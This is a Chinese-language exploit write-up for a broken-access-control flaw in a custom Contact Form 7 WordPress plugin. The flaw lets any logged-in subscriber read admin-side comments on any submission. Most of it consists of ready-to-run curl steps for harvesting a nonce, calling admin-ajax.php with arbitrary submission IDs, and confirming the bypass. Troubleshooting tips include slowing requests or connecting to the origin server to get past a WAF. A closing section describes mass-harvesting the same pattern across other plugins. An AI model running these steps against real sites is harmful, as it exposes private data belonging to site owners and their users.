# CF7 自研插件 load_submission_comments 越权读管理侧评论（missing capability check）

## 原理
管理侧 AJAX action `load_submission_comments` 仅注册 `wp_ajax_`（登录用户即可触发，未注册 nopriv），
handler 只校验 nonce、不校验 `current_user_can`（如 manage_options），也不校验 `submission_id`
的属主/存在性。WordPress nonce 与用户绑定，但插件管理页的内联 JS 对 subscriber 无条件下发
（subscriber 默认可访问 /wp-admin/ Dashboard/Profile），因此任意 subscriber 可自取有效 nonce
后查询任意 submission 的管理侧评论/备注。

## 前置条件
1. 一个可登录的 subscriber 账号（该站 /register/ 可自注册 + 邮箱验证；或已有 subscriber 会话）。
2. subscriber 可访问 /wp-admin/（WordPress 默认开放 Dashboard/Profile）。
3. 目标为装了该 CF7 自研插件的 WordPress 站。指纹：GET /wp-admin/ 页面内联 JS 出现
   `action:'load_submission_comments'`。

## 复现步骤（curl）

### ① subscriber 登录态自取 nonce
curl -s -b "wordpress_logged_in_<hash>=<subscriber_session>" https://<host>/wp-admin/ \
  | grep -oE "action: ?'load_submission_comments'.{0,120}"
# 判据：内联 JS 含 `action: 'load_submission_comments'` 与 `nonce: '<10位hex>'`
#（nonce 与用户绑定，但该页对 subscriber 无条件下发，无需管理员权限）

### ② 越权调用：读取任意 submission 的管理侧评论
curl -s -b "wordpress_logged_in_<hash>=<subscriber_session>" \
  https://<host>/wp-admin/admin-ajax.php \
  -d "action=load_submission_comments&submission_id=20536&nonce=<nonce>"
# 判据：HTTP 200 + 评论容器 HTML。评论为空时返回 `<p>No comments yet.</p>`（len=28）

### ③ 对象级越权证明（无属主/存在性校验）
同一 nonce 换 submission_id=1（他人数据）、submission_id=99999999（不存在）
→ 均 HTTP 200 + 评论容器。
# 说明 handler 对 submission_id 不做属主与存在性校验；有评论时即回显他人管理侧备注。

### ④ 定性对照：wp_ajax_ 特权动作而非公开接口
同一请求去掉 Cookie（匿名）→ HTTP 400，body `0`
# 判据：400 "0" = action 未注册 nopriv，仅 wp_ajax_（登录用户）特权动作。

### ⑤ 角色对照：坐实当前身份为 subscriber（越权执行管理侧动作）
curl -s -o /dev/null -w "%{http_code}\n" \
  -b "wordpress_logged_in_<hash>=<subscriber_session>" https://<host>/wp-admin/users.php
# 判据：403 "Sorry, you are not allowed to access this page."
#（users.php / options-general.php / plugins.php 均 403）

## 失败常见原因
- 返回 400 "0"：nonce 无效/过期。nonce 与用户+动作绑定（有效期 12–24h），必须用该账号自己
  从 /wp-admin/ 页面现取，不能复用他人或旧会话的 nonce。
- 返回 -1 / 400：未带登录 Cookie 或 Cookie 名不对——wordpress_logged_in_<hash> 的 hash 随
  站点 salt 不同，从登录响应 Set-Cookie 里抄全。
- 200 但 "No comments yet."：该 submission 下确实无评论，不代表漏洞不成立；换有评论的
  submission_id 验证回显，或以「handler 执行了任意 id」作为越权判据。
- Cloudflare/WAF 干扰：限速（>=2s/请求）或直连源站重试。

## 复用面（同类模式通杀）
WP 自研插件把管理 AJAX 只挂 `wp_ajax_`、handler 只校验 nonce 不校验 capability 的模式可批量
收割：subscriber 登录后 GET /wp-admin/，grep 内联 JS 里全部 `action:'...'` + `nonce:'...'`，
再逐个带 subscriber Cookie 打 admin-ajax；用「匿名 400 "0"」+「users.php 403」双对照定性，
即可证明 subscriber 执行了本应 manage_options 的管理侧动作。